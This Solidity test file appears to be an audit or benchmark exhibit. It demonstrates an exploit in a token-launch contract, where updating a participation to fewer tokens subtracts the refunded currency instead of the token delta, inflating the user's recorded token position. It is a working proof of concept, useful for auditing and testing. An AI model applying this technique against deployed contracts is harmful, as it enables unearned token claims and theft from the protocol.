// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import {CurrencyConfig, ParticipationRequest, UpdateParticipationRequest} from "../../src/Types.sol";

contract Exploit_39_L03_r4 is ExhibitHarness {
    function _setup() internal {
        _setupLaunchGroup();
        // 0.5 currency per token: refund currency < token delta -> token position inflated
        vm.startPrank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 5 * 10 ** 17, isEnabled: true})
        );
        vm.stopPrank();
    }

    function _participate() internal {
        ParticipationRequest memory req = _createParticipationRequest(); // 1000 tokens
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), 500 * 10 ** 18);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();
        _participate();

        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        // attacker updates from 1000 tokens (500 currency) to 500 tokens (250 currency)
        UpdateParticipationRequest memory upd = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: "newParticipationId1",
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 500 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(upd));
        vm.startPrank(user1);
        launch.updateParticipation(upd, sig);
        vm.stopPrank();

        // Correct accounting: user paid for 500 tokens -> recorded 500e18.
        // Buggy code subtracts refundCurrencyAmount (250e18) from token map -> 750e18.
        uint256 recorded = launch.getUserTokensByLaunchGroup(testLaunchGroupId, testUserId);
        assertEq(recorded, 1000 * 10 ** 18 - 250 * 10 ** 18, "token position not inflated");
        assertGt(
            recorded,
            launch.getParticipationInfo("newParticipationId1").tokenAmount,
            "recorded tokens exceed paid-for tokens"
        );
    }
}
